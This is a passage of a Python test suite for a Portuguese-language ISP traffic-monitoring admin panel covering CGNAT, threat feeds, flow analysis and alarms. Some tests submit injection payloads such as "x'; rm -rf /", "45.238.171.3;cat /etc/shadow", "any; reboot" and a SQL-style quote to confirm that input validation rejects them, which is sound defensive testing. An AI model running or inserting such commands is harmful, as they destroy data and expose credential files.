        user = self.login()
        self.env["ORBYMON_NAT_ALLOWED_UIDS"] = str(user["id"])
        start = datetime(2026, 12, 17, 16, 35)
        end = datetime(2026, 12, 18, 16, 30)
        with mock.patch.object(self.db, "_q",
                               side_effect=[(280, start, end, 2000), [], []],
                               create=True):
            resp = self.c.get(path)
        self.assertEqual(resp.status_code, 200)
        self.assertIn("Comparação diária disponível".encode(), resp.data)
        self.assertIn("não demonstra ataque".encode(), resp.data)
        self.assertIn("Nenhum alerta ou bloqueio".encode(), resp.data)

    def test_nat_security_requires_allowlist(self):
        self.assertEqual(self.c.get("/cgnat-seguranca").status_code,302)
        user=self.login()
        self.assertEqual(self.c.get("/cgnat-seguranca").status_code,403)
        self.env["ORBYMON_NAT_ALLOWED_UIDS"]=str(user["id"])
        with mock.patch("fmn_filters.admin.nat_security_view.read",return_value=([],"",None)):
            r=self.c.get("/cgnat-seguranca")
            self.assertEqual(r.status_code,200)
            self.assertIn(b"Leaf",r.data)
        r=self.c.get("/cgnat-mikrotik")
        self.assertNotIn(b"Consultar NAT + login PPPoE",r.data)

    # ----- paginas
    def test_status_page(self):
        self.login()
        with mock.patch("fmn_filters.admin.app.subprocess.run") as run:
            run.return_value = mock.Mock(stdout="active\n")
            r = self.c.get("/")
        self.assertEqual(r.status_code, 200)
        self.assertIn(b"IN UDP volumetrico", r.data)
        self.assertIn(b"123.456", r.data)

    def test_network_save(self):
        self.login()
        r = self.post("/rede", provider_name="Provedor X", asns="AS262687, 64500",
                      protected_cidrs="187.87.201.0/24\n45.238.170.0/23",
                      ipv6_protected_cidrs="2804:4fa8::/32", inside_private_cidrs="100.64.64.0/19",
                      extra_infrastructure_cidrs="187.87.201.193/32", a10_sources="10.100.10.10",
                      pool_rows="2", pool_cidr_0="45.238.170.64/26", pool_name_0="NAT-POOL-08", pool_users_0="32",
                      pool_cidr_1="45.238.171.192/26", pool_name_1="NAT-POOL-12", pool_users_1="16")
        self.assertEqual(r.status_code, 302)
        cfg = json.loads(Path(self.env["ORBYMON_CONFIG"]).read_text())
        prof = json.loads(Path(cfg["cgnat_profile_path"]).read_text())
        self.assertEqual(cfg["asns"], [262687, 64500])
        self.assertEqual(cfg["provider_name"], "Provedor X")
        self.assertEqual(prof["cgnat_pools"], ["45.238.170.64/26", "45.238.171.192/26"])
        self.assertEqual(prof["cgnat_pool_metadata"]["45.238.171.192/26"]["max_users_per_ip"], 16)
        self.assertEqual(self.db.audits[-1][1], "rede_alterada")
        self.assertIn(("pool", "45.238.171.192/26", "NAT-POOL-12"), [r[:3] for r in self.db.synced])
        self.assertEqual(self.c.get("/rede").status_code, 200)

    def test_network_invalid_is_rejected(self):
        self.login()
        before = Path(self.env["ORBYMON_CONFIG"]).read_text()
        r = self.post("/rede", protected_cidrs="999.1.1.0/24", pool_rows="0")
        self.assertEqual(r.status_code, 302)
        self.assertEqual(Path(self.env["ORBYMON_CONFIG"]).read_text(), before)
        self.assertIn("Não salvo".encode(), self.c.get("/rede").data)

    def test_borders(self):
        self.login()
        self.post("/bordas", action="nome", if_index="334", if_name="Vlanif2511 (PTT)")
        self.assertEqual(self.db.ifnames[334], "Vlanif2511 (PTT)")
        page = self.c.get("/bordas")
        self.assertIn(b"Vlanif2511 (PTT)", page.data)
        self.post("/bordas", action="bordas", edge="334", extra_edges="412")
        cfg = json.loads(Path(self.env["ORBYMON_CONFIG"]).read_text())
        self.assertEqual(cfg["observation_ifindexes"], {"in": [334, 412], "out": [334, 412]})
        self.post("/bordas", action="nome", if_index="335", if_name="<script>")
        self.assertNotIn(335, self.db.ifnames)

    def test_rules_edit(self):
        self.login()
        cfg = json.loads(Path(self.env["ORBYMON_CONFIG"]).read_text())
        self.assertEqual(self.c.get("/regras").status_code, 200)
        data = {"cooldown_minutes": "20", "settle_minutes": "2"}
        for i, rule in enumerate(cfg["rules"]):
            if rule["enabled"]:
                data["r%d_enabled" % i] = "1"
            data["r%d_severity" % i] = rule["severity"]
            data["r%d_consecutive" % i] = str(rule["consecutive_minutes"])
        for i, rule in enumerate(cfg["nat_rules"]):
            data["n%d_enabled" % i] = "1" if rule["enabled"] else ""
            data["n%d_severity" % i] = rule["severity"]
        data["r0_dedicated_min_pps"] = "65000,5"
        self.post("/regras", **data)
        new = json.loads(Path(self.env["ORBYMON_CONFIG"]).read_text())
        self.assertEqual(new["rules"][0]["limits"]["dedicated"]["min_pps"], 65000.5)
        self.assertEqual(new["cooldown_minutes"], 20)
        self.assertIn("min_pps", self.db.audits[-1][2])

    def test_calibration_page_and_apply(self):
        self.login()
        cfg = json.loads(Path(self.env["ORBYMON_CONFIG"]).read_text())
        cfg["rules"][0]["limits"]["dedicated"]["min_pps"] = 1234
        calib = Path(self.env["ORBYMON_CALIBRATION_DIR"])
        (calib / "bidir.proposed.json").write_text(json.dumps(cfg))
        (calib / "relatorio-diario.json").write_text(json.dumps(
            {"periodo_utc": ["a", "b"], "minutos_com_dados": 1440, "fator": 2.0}))
        page = self.c.get("/regras")
        self.assertIn(b"1234", page.data)
        self.post("/regras", action="calibracao")
        new = json.loads(Path(self.env["ORBYMON_CONFIG"]).read_text())
        self.assertEqual(new["rules"][0]["limits"]["dedicated"]["min_pps"], 1234)

    def test_telegram_keeps_token_and_masks_it(self):
        self.login()
        page = self.c.get("/telegram")
        self.assertNotIn(TOKEN.encode(), page.data)
        self.assertIn(b"123456:", page.data)
        self.post("/telegram", token="", chats="-1001, -1002", min_severity="critical", reminder="30", close="20",
                  grafana_url="https://10.0.0.1:3000", site="POP Centro")
        values = read_env(Path(self.env["ORBYMON_TELEGRAM_ENV"]))
        self.assertEqual(values["TELEGRAM_BOT_TOKEN"], TOKEN)
        self.assertEqual(values["TELEGRAM_CHAT_IDS"], "-1001,-1002")
        self.assertNotIn(TOKEN, json.dumps(self.db.audits))           # token nunca na auditoria
        before = Path(self.env["ORBYMON_TELEGRAM_ENV"]).read_text()
        self.post("/telegram", token="", chats="-1001", min_severity="high", reminder="30", close="20",
                  site="x'; touch /tmp/x; '")
        self.assertEqual(Path(self.env["ORBYMON_TELEGRAM_ENV"]).read_text(), before)
        self.post("/telegram", action="teste")
        self.assertIn("Teste do painel", self.sent[-1])
        self.post("/telegram", action="chats")
        self.assertIn(b"-1009 (NOC)", self.c.get("/telegram").data)

    def test_retention(self):
        self.login()
        self.post("/retencao", log_days="7", flow_days="10")
        values = read_env(Path(self.env["ORBYMON_RETENTION_ENV"]))
        self.assertEqual(values, {"ORBYMON_LOG_RETENTION_DAYS": "7", "ORBYMON_FLOW_RETENTION_DAYS": "10"})

    def test_users(self):
        me = self.login()
        self.post("/usuarios", action="criar", username="operador", password="provisoria-1234")
        other = self.db.user(username="operador")
        self.assertTrue(other["must_change_password"])
        self.post("/usuarios", action="desativar", uid=str(me["id"]))
        self.assertFalse(self.db.user(uid=me["id"])["disabled"])
        self.db.set_totp(other["id"], "AAAA", True)
        self.post("/usuarios", action="reset2fa", uid=str(other["id"]))
        self.assertFalse(self.db.user(uid=other["id"])["totp_enabled"])
        self.post("/usuarios", action="excluir", uid=str(other["id"]))
        self.assertIsNone(self.db.user(username="operador"))
        self.assertEqual(self.c.get("/auditoria").status_code, 200)


    # ----- etapa 2
    def test_reputation_page_and_settings(self):
        self.login()
        page = self.c.get("/reputacao")
        self.assertEqual(page.status_code, 200)
        self.assertIn(b"100.64.65.10", page.data)
        self.assertIn(b"blocklist.de SSH", page.data)
        key = "a1" * 40
        self.post("/reputacao", src=["blocklist_de_ssh", "ipsum", "abuseipdb"], dnsbl="1", heavy_every_h="12",
                  abuseipdb_key=key)
        values = read_env(Path(self.env["ORBYMON_REPUTATION_ENV"]))
        self.assertEqual(values["ABUSEIPDB_API_KEY"], key)
        self.assertEqual(values["ORBYMON_REP_HEAVY_EVERY_H"], "12")
        self.assertIn("ciarmy", values["ORBYMON_REP_DISABLED"])
        self.assertNotIn("ipsum", values["ORBYMON_REP_DISABLED"])
        self.assertNotIn(key, json.dumps(self.db.audits))
        page = self.c.get("/reputacao")
        self.assertNotIn(key.encode(), page.data)
        self.post("/reputacao", src=["ipsum"], heavy_every_h="6", abuseipdb_key="")     # mantem a chave
        self.assertEqual(read_env(Path(self.env["ORBYMON_REPUTATION_ENV"]))["ABUSEIPDB_API_KEY"], key)
        self.post("/reputacao", src=["ipsum"], heavy_every_h="6", abuseipdb_key="x'; rm -rf /")
        self.assertEqual(read_env(Path(self.env["ORBYMON_REPUTATION_ENV"]))["ABUSEIPDB_API_KEY"], key)

    def test_reputation_csv_filters_and_dqs_key(self):
        self.login()
        csv_resp = self.c.get("/reputacao/exportar.csv")
        self.assertEqual(csv_resp.status_code, 200)
        self.assertTrue(csv_resp.data.startswith(bytes.fromhex("efbbbf")))
        self.assertIn(b"45.238.170.70", csv_resp.data)
        self.assertIn("attachment;", csv_resp.headers["Content-Disposition"])
        self.assertIn("IP ou bloco", csv_resp.data.decode("utf-8-sig"))
        self.assertEqual(self.c.get("/reputacao?estado=errado").status_code, 400)
        self.assertEqual(self.c.get("/reputacao?bloco=192.0.2.0/24").status_code, 200)
        self.assertNotIn(b"45.238.170.70", self.c.get("/reputacao?bloco=192.0.2.0/24").data)
        self.post("/reputacao", src=["dnsbl_spamhaus_zen"], dnsbl="1",
                  heavy_every_h="6", spamhaus_dqs_key="A" * 26)
        config = read_env(Path(self.env["ORBYMON_REPUTATION_ENV"]))
        self.assertEqual(config["SPAMHAUS_DQS_KEY"], "A" * 26)
        self.assertTrue(self.db.dnsbl_invalidated)
        self.assertNotIn(("A" * 26).encode(), self.c.get("/reputacao").data)
        self.assertNotIn("A" * 26, json.dumps(self.db.audits))

    def test_threats_page_filters_and_secret_key(self):
        self.login()
        page = self.c.get("/ameacas?cat=bot&dias=30&ip=100.64.70.39")
        self.assertEqual(page.status_code, 200)
        self.assertIn(b"Mirai", page.data)
        self.assertIn(b"NAT-POOL-08", page.data)
        self.assertEqual(self.db.threat_args, ("bot", "100.64.70.39", 30))
        self.c.get("/ameacas?cat=x&dias=999&ip=1.2.3.4'--")
        self.assertEqual(self.db.threat_args, ("", "", 7))
        key = "Ab1" * 16
        self.post("/ameacas", src=["feodo", "threatfox"], refresh_h="12", threatfox_key=key, events_rep="1")
        values = read_env(Path(self.env["ORBYMON_THREAT_ENV"]))
        self.assertEqual(values["THREATFOX_AUTH_KEY"], key)
        self.assertEqual(values["ORBYMON_THREAT_REFRESH_H"], "12")
        self.assertEqual(values["ORBYMON_THREAT_EVENTS_REPUTATION"], "1")
        self.assertIn("ipsum", values["ORBYMON_THREAT_DISABLED"])
        self.assertNotIn("feodo", values["ORBYMON_THREAT_DISABLED"])
        self.assertNotIn(key, json.dumps(self.db.audits))
        self.assertNotIn(key.encode(), self.c.get("/ameacas").data)
        self.post("/ameacas", src=["feodo"], refresh_h="6", threatfox_key="")             # mantem a chave
        self.assertEqual(read_env(Path(self.env["ORBYMON_THREAT_ENV"]))["THREATFOX_AUTH_KEY"], key)
        self.post("/ameacas", src=["feodo"], refresh_h="6", threatfox_key="x'; rm -rf /")
        self.assertEqual(read_env(Path(self.env["ORBYMON_THREAT_ENV"]))["THREATFOX_AUTH_KEY"], key)
        self.post("/ameacas", src=["feodo"], refresh_h="6", clear_key="1")
        self.assertEqual(read_env(Path(self.env["ORBYMON_THREAT_ENV"]))["THREATFOX_AUTH_KEY"], "")

    def test_transit_networks_page(self):
        self.login()
        self.assertEqual(self.c.get("/redes-bgp").status_code, 200)
        cfg = ConfigStore(Paths(self.env))
        old_profile = cfg.profile()
        old_enabled = cfg.bidir()["enabled"]
        self.post("/redes-bgp", customers="Cliente A | 61793 | 201.130.28.0/23 2804:1968::/33")
        self.assertEqual(cfg.bidir()["transit_customers"][0]["asn"], 61793)
        self.assertEqual(cfg.profile(), old_profile)
        self.assertEqual(cfg.bidir()["enabled"], old_enabled)
        page = self.c.get("/redes-bgp").data.decode()
        # O nome no textarea não comprova que a tabela foi renderizada.
        self.assertIn("<td>Rede própria</td>", page)
        self.assertIn("<td>Cliente A</td><td>61793</td><td>201.130.28.0/23, 2804:1968::/33</td>", page)
        self.assertEqual(page.count("<tr>"), 3)  # cabeçalho + própria + cliente
        self.assertIn("horário do servidor", page)
        self.assertIn("UTC:", page)
        with mock.patch("fmn_filters.transit_customers.report_query", return_value=("SELECT 1", ())), \
                mock.patch.object(self.db, "_q", create=True, return_value=[(1, "in", 37500000, 30000, 5)]):
            traffic = self.c.get("/redes-bgp?traffic=1").data.decode()
        self.assertIn("<td>Cliente A</td><td>61793</td><td>201.130.28.0/23, 2804:1968::/33</td>", traffic)
        self.assertIn("1.00 / 100", traffic)
        self.assertEqual(traffic.count("<tr>"), 3)
        before = cfg.bidir()
        self.post("/redes-bgp", customers="A | 61793 | 201.130.28.0/23\nB | 61793 | 201.130.28.0/24")
        self.assertEqual(cfg.bidir(), before)
        self.assertEqual(self.c.post("/redes-bgp", data={"customers": ""}).status_code, 400)

    def test_own_asn_association(self):
        self.login()
        cfg = ConfigStore(Paths(self.env))
        before = cfg.bidir()
        profile = cfg.profile()
        prefix = profile["protected_cidrs"][0]
        self.post("/redes-bgp", action="own_asns", own_asn_prefixes="61793 | " + prefix)
        after = cfg.bidir()
        self.assertEqual(after["own_asn_prefixes"], [{"asn": 61793, "cidrs": [prefix]}])
        self.assertEqual({k: v for k, v in after.items() if k != "own_asn_prefixes"},
                         {k: v for k, v in before.items() if k != "own_asn_prefixes"})
        self.assertEqual(cfg.profile(), profile)
        self.assertIn(("61793 | " + prefix).encode(), self.c.get("/redes-bgp").data)
        self.post("/redes-bgp", action="own_asns", own_asn_prefixes="61793 | 8.8.8.0/24")
        self.assertEqual(cfg.bidir(), after)
        self.post("/redes-bgp", customers="Cliente | 61793 | 201.130.28.0/23")
        self.assertEqual(cfg.bidir()["own_asn_prefixes"], after["own_asn_prefixes"])

    def test_asn_groups_page(self):
        self.login()
        page = self.c.get("/grupos-asn")
        self.assertEqual(page.status_code, 200)
        self.assertIn("Google / YouTube".encode(), page.data)
        self.post("/grupos-asn", gid="1", name="  Google   YouTube ", members="AS15169, 36040\n177.10.0.0/22", sort="10")
        self.assertEqual(self.db.saved_group, (1, "Google YouTube", "15169 36040 177.10.0.0/22", 10, "admin"))
        self.db.saved_group = None
        self.post("/grupos-asn", gid="0", name="Outros", members="15169", sort="5")
        self.post("/grupos-asn", gid="0", name="X1", members="google.com", sort="5")
        self.post("/grupos-asn", gid="0", name="X2", members="", sort="5")
        self.assertIsNone(self.db.saved_group)
        self.post("/grupos-asn", gid="1", action="excluir")
        self.assertEqual(self.db.deleted_group, 1)

    def test_investigate_with_port_and_email(self):
        from datetime import timezone as tzm
        nat = Path(self.env["ORBYMON_NAT_DIR"])
        ts = datetime(2026, 10, 30, 13, 50, tzinfo=tzm.utc).timestamp()
        (nat / "nat-events-2026103013.tsv").write_text(
            "%.3f\ta\ttcp\t100.64.65.10\t40001\t45.238.170.70\t51234\t%.3f\n" % (ts, ts))
        self.login()
        r = self.post("/investigar", ip="45.238.170.70", time="2026-10-30 10:55:01", tz="America/Sao_Paulo",
                      port="51234", window="10")
        self.assertEqual(r.status_code, 200)
        self.assertIn("Assinante identificado: 100.64.65.10".encode(), r.data)
        self.assertIn("confiança alta".encode(), r.data)
        email = "Date: Fri, 30 Oct 2026 15:00:00 +0100\n\nOct 30 14:55:01 h sshd[1]: Failed password for root " \
                "from 45.238.170.70 port 51234 ssh2\n"
        r = self.post("/investigar", email=email, tz="Europe/Berlin", window="10")
        self.assertIn("Assinante identificado: 100.64.65.10".encode(), r.data)
        self.assertEqual(self.db.audits[-1][1], "investigacao")
        r = self.post("/investigar", email="nada aqui 8.8.8.8", tz="UTC")
        self.assertIn("nenhum IP deste provedor".encode(), r.data)
        r = self.post("/investigar", ip="45.238.170.70", time="ontem", tz="UTC")
        self.assertIn("horário não reconhecido".encode(), r.data)

    def test_investigate_history(self):
        self.login()
        r = self.c.get("/investigar?ip=100.64.65.10")
        self.assertEqual(r.status_code, 200)
        self.assertIn("Histórico de 100.64.65.10".encode(), r.data)
        self.assertEqual(self.c.get("/investigar?ip=nao-e-ip").status_code, 200)


    def test_quick_analysis_page_requires_login_and_shows_presets(self):
        unauth = self.c.get("/analise/rapida")
        self.assertEqual(unauth.status_code, 302)
        self.assertIn("/login", unauth.headers["Location"])
        self.login()
        page = self.c.get("/analise/rapida")
        self.assertEqual(page.status_code, 200)
        self.assertIn("Consultas rápidas".encode(), page.data)
        self.assertIn(b"p:tcp-9200", page.data)
        self.assertIn(b"p:ssh-telnet", page.data)
        self.assertIn("Análise avançada".encode(), page.data)
        self.assertIn("Consultas rápidas".encode(), self.c.get("/analise/rapida").data)

    def test_quick_analysis_validates_ip_and_saves_template(self):
        self.login()
        from fmn_filters import flow_query as fq
        with mock.patch.object(fq, "run") as runner:
            t0 = datetime(2026,12,20,14,20)
            runner.return_value = fq.Result(
                mode="dstip", order="bytes", expr="src ip 45.238.171.120",
                expanded="src ip 45.238.171.120", start=t0,
                end=t0+timedelta(minutes=15), files=1,
                columns=[], rows=[], summary={"flows":1,"bytes":0,"packets":0,"avg_bps":0},
                series=[], notes=[], elapsed=0.1)
            invalid = self.post("/analise/rapida", filter="p:ssh-telnet",
                                ip="45.238.171.3;cat /etc/shadow", period="60",
                                action="executar")
            self.assertIn("IP IPv4 ou IPv6 válido".encode(), invalid.data)
            runner.assert_not_called()
            valid = self.post("/analise/rapida", filter="p:tcp-9200",
                              ip="45.238.171.120", period="15", action="executar")
            self.assertEqual(valid.status_code, 200, valid.data[:300])
            self.assertTrue(runner.called)
            expr = runner.call_args.args[0]
            self.assertIn("src ip 45.238.171.120", expr)
            self.assertIn("dst port 9200", expr)
            csv_page = self.post("/analise/rapida", filter="p:tcp-9200",
                                 ip="45.238.171.120", period="15", action="exportar")
            self.assertEqual(csv_page.status_code, 200)
            self.assertIn("text/csv", csv_page.headers["Content-Type"])
            self.assertEqual(csv_page.data[:3], bytes([239, 187, 191]))
        saved = self.post("/analise/rapida", filter="p:tcp-9200",
                          action="favoritar", name="Investigação TCP 9200")
        self.assertEqual(saved.status_code, 200)
        matches = [x for x in self.db.saved if x["name"] == "Investigação TCP 9200"]
        self.assertTrue(matches)
        self.assertIn("{ip}", matches[0]["expr"])

    def test_saved_visualization_reopens_previous_result_without_nfdump(self):
        self.login()
        from fmn_filters import flow_query as fq
        now = datetime.now(timezone.utc).replace(tzinfo=None, microsecond=0)
        result = fq.Result(
            mode="dstip", order="bytes", expr="proto udp and dst port 443",
            expanded="proto udp and dst port 443",
            start=now-timedelta(minutes=15), end=now, files=30,
            columns=["IP de destino", "Fluxos", "Pacotes", "Bytes", "pps", "bps"],
            rows=[{"IP de destino":"8.8.8.8","Fluxos":3,"Pacotes":500,
                   "Bytes":204800,"pps":5,"bps":8000, "_tags":{}}],
            summary={"flows":3,"packets":500,"bytes":204800,"avg_bps":8000,"avg_pps":5},
            series=[], notes=[], elapsed=0.1)
        args = dict(expr="proto udp and dst port 443", mode="dstip", order="bytes",
                    limit="20", period="60", tz="America/Bahia")
        with mock.patch.object(fq,"run",return_value=result) as runner:
            response = self.post("/analise", action="executar", **args)
            self.assertEqual(response.status_code, 200, response.data[:250])
            self.assertIn(b"8.8.8.8", response.data)
            saved = self.post("/analise", action="salvar_visao",
                              view_name="Consulta UDP 443", **args)
            self.assertEqual(saved.status_code, 200, saved.data[:250])
            self.assertIn("Visualização pessoal salva".encode(), saved.data)
            self.assertIsNotNone(self.db.views_db[1]["snapshot_json"])
            runner.reset_mock()
            reopened = self.c.get("/analise?v=1")
            self.assertEqual(reopened.status_code, 200, reopened.data[:250])
            self.assertIn("Resultado histórico salvo".encode(), reopened.data)
            self.assertIn(b"8.8.8.8", reopened.data)
            runner.assert_not_called()
            # Nem o parâmetro legado run=1 pode executar um preset histórico.
            ignored_run = self.c.get("/analise?v=1&run=1")
            self.assertEqual(ignored_run.status_code, 200)
            self.assertIn("Resultado histórico salvo".encode(), ignored_run.data)
            runner.assert_not_called()
            # Reexecutar foi uma ação do usuário: pode atualizar o histórico.
            refreshed = self.post("/analise", action="executar", view_id="1", **args)
            self.assertEqual(refreshed.status_code, 200, refreshed.data[:250])
            self.assertEqual(runner.call_count,1)

    def test_saved_visualization_old_favorite_explains_missing_history(self):
        self.login()
        self.db.save_analysis_view("admin", "Antigo", "any", "dstip",
                                   "bytes", 20, "60", "UTC", None, None)
        page = self.c.get("/analise?v=1")
        self.assertEqual(page.status_code,200)
        self.assertIn("Esta visualização ainda não tem resultado salvo".encode(),page.data)
        self.assertNotIn("Resultado histórico salvo".encode(),page.data)
        # Snapshot de outro usuário nunca é devolvido pelo store.
        self.assertIsNone(self.db.analysis_view_snapshot("outro",1))

    def test_outbound_calibration_not_run_implicitly_or_on_post(self):
        from fmn_filters import soc_outbound_calibration as oc
        self.login()
        with mock.patch.object(oc, "audit") as audit:
            page = self.c.get("/analise")
            self.assertEqual(page.status_code, 200)
            self.assertIn("Calibração experimental de saída".encode(), page.data)
            self.assertIn(b'name="soc_outbound" value="1"', page.data)
            audit.assert_not_called()
            p = self.post("/analise", expr="", action="montar")
            self.assertEqual(p.status_code, 200)
            audit.assert_not_called()

    def test_outbound_calibration_read_only_in_existing_analysis(self):
        from fmn_filters import soc_outbound_calibration as oc
        self.login()
        end = datetime(2026, 12, 23, 11)
        report = dict(
            start_utc=end - timedelta(hours=24), end_utc=end,
            blocks_complete=4, blocks_expected=4,
            preselected_matching_filter=3, signature_count=2, source_count=1,
            snapshot_rows_checked=100, metadata_incomplete=0,
            scan_windows_observed=144, scan_windows_expected=144,
            scan_findings_observed=2,
            sources=[dict(
                ip="45.238.171.121", protocol="tcp", network="Rede propria",
                scope="pool CGNAT configurado", candidate_blocks=2,
                candidate_observations=3, max_qualified_hours=2,
                candidate_ports=[21, 22], snapshot_ports=[21, 22, 993],
                observed_slices=10, multiport_slices=8, multiport_pct=80.0,
                same_target_multiport_slices=1,
                different_destinations=20, scan_tcp_findings=2,
                scan_tcp_window_count=2, scan_tcp_kinds=["horizontal"],
                pattern="multiporta distribuido")],
            sources_truncated=False, warnings=["Sem atribuicao individual"],
        )
        url = ("/analise?soc_outbound=1&soc_outbound_ip=45.238.171.121"
               "&soc_outbound_end=2026-12-23T11:00:00")
        with mock.patch.object(oc, "audit", return_value=report) as aud:
            page = self.c.get(url)
            self.assertEqual(page.status_code, 200, page.data[:300])
            self.assertIn(b"45.238.171.121", page.data)
            self.assertIn(b"80.0%", page.data)
            self.assertIn(b"pool CGNAT configurado", page.data)
            self.assertIn(b"144/144", page.data)
            self.assertIn(b"horizontal", page.data)
            self.assertIn(b"Sem atribuicao individual", page.data)
            self.assertEqual(aud.call_count, 1)
            self.assertEqual(aud.call_args.kwargs["end"], end)
            self.assertEqual(aud.call_args.kwargs["ip_filter"], "45.238.171.121")
            self.assertEqual(aud.call_args.args[0].__class__.__name__, "Cur")
        with mock.patch.object(oc, "audit") as aud:
            error = self.c.get("/analise?soc_outbound=1&soc_outbound_end=invalid")
            self.assertEqual(error.status_code, 200)
            self.assertIn("Fim UTC invalido".encode(), error.data)
            aud.assert_not_called()

    @unittest.skipUnless(os.path.isfile(resolve_nfdump()), "nfdump ausente")
    def test_analysis_page(self):
        self.login()
        page = self.c.get("/analise")
        self.assertEqual(page.status_code, 200)
        self.assertIn(b"Recebido: SYN", page.data)
        r = self.post("/analise", expr="@dst_rede", mode="dstip", order="bytes", limit="10", period="60",
                      tz="UTC", action="executar")
        self.assertEqual(r.status_code, 200, r.data[:300])
        self.assertIn(b"45.238.170.70", r.data)
        self.assertIn(b"pool NAT-POOL-08", r.data)
        self.assertIn(b"Filtro executado", r.data)                   # atalho @dst_rede expandido
        self.assertEqual(self.db.audits[-1][1], "analise")
        r = self.post("/analise", expr="proto udp and dst port 0", mode="flows", order="bytes", limit="3",
                      period="60", tz="UTC", action="executar")
        self.assertIn("quem é?".encode(), r.data)
        r = self.post("/analise", expr="dst ip 1.2.3", mode="ip", period="60", action="executar")
        # nfdump 1.7.5 mudou a mensagem, mas ambos rejeitam IP incompleto.
        self.assertRegex(r.data, rb"incomplete IP|Can not parse/lookup [^<]* to an IP address")
        self.post("/analise", expr="@src_pools and dst port 25", name="Spam dos pools", action="salvar")
        mine = [x for x in self.db.saved if x["name"] == "Spam dos pools"][0]
        self.assertEqual(mine["created_by"], "admin")
        page = self.c.get("/analise?f=%d&run=1&period=60" % mine["id"])
        self.assertIn(b"@src_pools and dst port 25", page.data)
        self.post("/analise", fid=str(mine["id"]), action="excluir")
        self.assertFalse([x for x in self.db.saved if x["name"] == "Spam dos pools"])
        self.post("/analise", fid="1", action="excluir")                 # modelo pronto nao se exclui
        self.assertTrue([x for x in self.db.saved if x["id"] == 1])


    def test_alarm_toggle_from_list(self):
        self.login()
        page = self.c.get("/alarmes")
        self.assertIn(b"Desligar", page.data)
        r = self.post("/alarmes/1/alternar")
        self.assertEqual(r.status_code, 302)
        self.assertFalse(self.db.alarm_rules[1]["enabled"])
        self.assertEqual(self.db.audits[-1][1], "alarme_desligado")
        self.assertIn(b"Ligar", self.c.get("/alarmes").data)
        self.assertEqual(self.post("/alarmes/99/alternar").status_code, 404)

    def test_alarm_pages(self):
        # Este teste simula fluxos reais e depende do binario nfdump.
        # O job unitario nao instala ferramentas do ambiente de coleta.
        from fmn_filters.flow_query import NFDUMP
        if not os.path.isfile(NFDUMP):
            self.skipTest("nfdump ausente (teste de integracao)")
        self.login()
        page = self.c.get("/alarmes")
        self.assertEqual(page.status_code, 200)
        for text in (b"SYN flood recebido", b"Incidente", b"NAT-POOL-08", b"100.64.65.10", b"pacotes/s &gt; 20000"):
            self.assertIn(text, page.data)
        page = self.c.get("/alarmes/1")
        self.assertEqual(page.status_code, 200)
        self.assertIn(b'class="hit"', page.data)                       # historico com minutos que casaram
        self.assertEqual(self.c.get("/alarmes/99").status_code, 404)
        form = dict(name="Flood no pool", severity="critical", direction="in", expr="@dst_rede", logic="and",
                    c0_metric="mbps", c0_op="gt", c0_value="5", c0_window="15",
                    c1_metric="flows", c1_op="above_avg", c1_value="", c1_window="15",
                    consecutive="2", resolve_after="3", agg="dstip", top="3", retention_days="7", notify="1")
        r = self.post("/alarmes/nova", action="testar", test_minutes="30", **form)
        self.assertEqual(r.status_code, 200, r.data[:300])
        self.assertIn("Teste com o tráfego real".encode(), r.data)
        self.assertEqual(len(self.db.alarm_rules), 1)                  # testar nao grava
        r = self.post("/alarmes/nova", action="usar_filtro", saved_id="1", **form)
        self.assertIn(b"flags S", r.data)
        bad = dict(form, c0_op="below_avg", c0_value="150")
        r = self.post("/alarmes/nova", action="salvar", **bad)
        self.assertIn(b'class="flash"', r.data)
        self.assertEqual(len(self.db.alarm_rules), 1)
        r = self.post("/alarmes/nova", action="salvar", **form)
        self.assertEqual(r.status_code, 302)
        new = self.db.alarm_rules[2]
        self.assertEqual((new["name"], new["enabled"], new["definition"]["conditions"][0]["value"]),
                         ("Flood no pool", False, 5.0))
        self.assertEqual(len(new["definition"]["conditions"]), 1)
        self.assertEqual(self.db.audits[-1][1], "alarme_salvo")
        self.post("/alarmes/2", action="ligar")
        self.assertTrue(self.db.alarm_rules[2]["enabled"])
        self.post("/alarmes/2", action="excluir")
        self.assertNotIn(2, self.db.alarm_rules)
        self.assertEqual(self.db.audits[-1][1], "alarme_excluido")
        r = self.post("/alarmes/nova", action="salvar", **dict(form, expr="any; reboot"))
        self.assertNotIn(3, self.db.alarm_rules)


    def test_exceptions_page(self):
        self.login()
        self.assertEqual(self.c.get("/excecoes").status_code, 200)
        r = self.post("/excecoes", kind="cidr", value="187.87.201.53", side="local", direction="out",
                      rule_name="", action="ignore", factor="1", note="DNS recursivo", days="")
        self.assertEqual(r.status_code, 302)
        self.assertEqual(self.db.excs[0]["value"], "187.87.201.53/32")
        self.assertEqual(self.db.audits[-1][1], "excecao_salva")
        r = self.post("/excecoes", action="preset", asn="15169", direction="in", rule_name="")
        self.assertEqual(self.db.excs[1]["kind"], "asn")
        self.assertEqual(self.db.synced_ids, (2,))                      # prefixos buscados na hora
        r = self.post("/excecoes", kind="cidr", value="0.0.0.0/0", side="remote", direction="any", rule_name="",
                      action="ignore", factor="1", note="", days="")
        self.assertEqual(len(self.db.excs), 2)
        r = self.post("/excecoes", kind="cidr", value="45.238.170.70", side="remote", direction="any",
                      rule_name="", action="multiply", factor="3", note="", days="")
        self.assertEqual(len(self.db.excs), 2)                          # multiplicador so do lado local
        r = self.post("/excecoes", kind="cidr", value="45.238.170.70", side="local", direction="in",
                      rule_name="Regra que nao existe", action="ignore", factor="1", note="", days="")
        self.assertEqual(len(self.db.excs), 2)
        page = self.c.get("/excecoes")
        self.assertIn(b"187.87.201.53/32", page.data)
        self.assertIn(b"AS15169", page.data)
        page = self.c.get("/excecoes?kind=cidr&value=45.238.170.70&side=local&action=multiply")
        self.assertIn(b'value="45.238.170.70"', page.data)
        self.post("/excecoes", action="excluir", id="1")
        self.assertEqual([e["id"] for e in self.db.excs], [2])
        self.assertEqual(self.db.audits[-1][1], "excecao_excluida")

    def test_baseline_page(self):
        self.login()
        page = self.c.get("/base")
        self.assertEqual(page.status_code, 200, page.data[:300])
        self.assertIn(b"Linha de base", page.data)
        r = self.post("/base", enabled="1", factor="2,5", floor_pct="20", min_days="3", timezone="America/Bahia")
        self.assertEqual(r.status_code, 302)
        page = self.c.get("/base")
        self.assertIn(b'value="2.5"', page.data)
        self.assertIn(b"America/Bahia", page.data)
        r = self.post("/base", enabled="1", factor="50", floor_pct="20", min_days="3", timezone="America/Bahia")
        self.assertIn("Não salvo".encode(), self.c.get("/base").data)


    def test_health_page(self):
        self.login()
        page = self.c.get("/saude")
        self.assertIn(b"setup-health.sh", page.data)
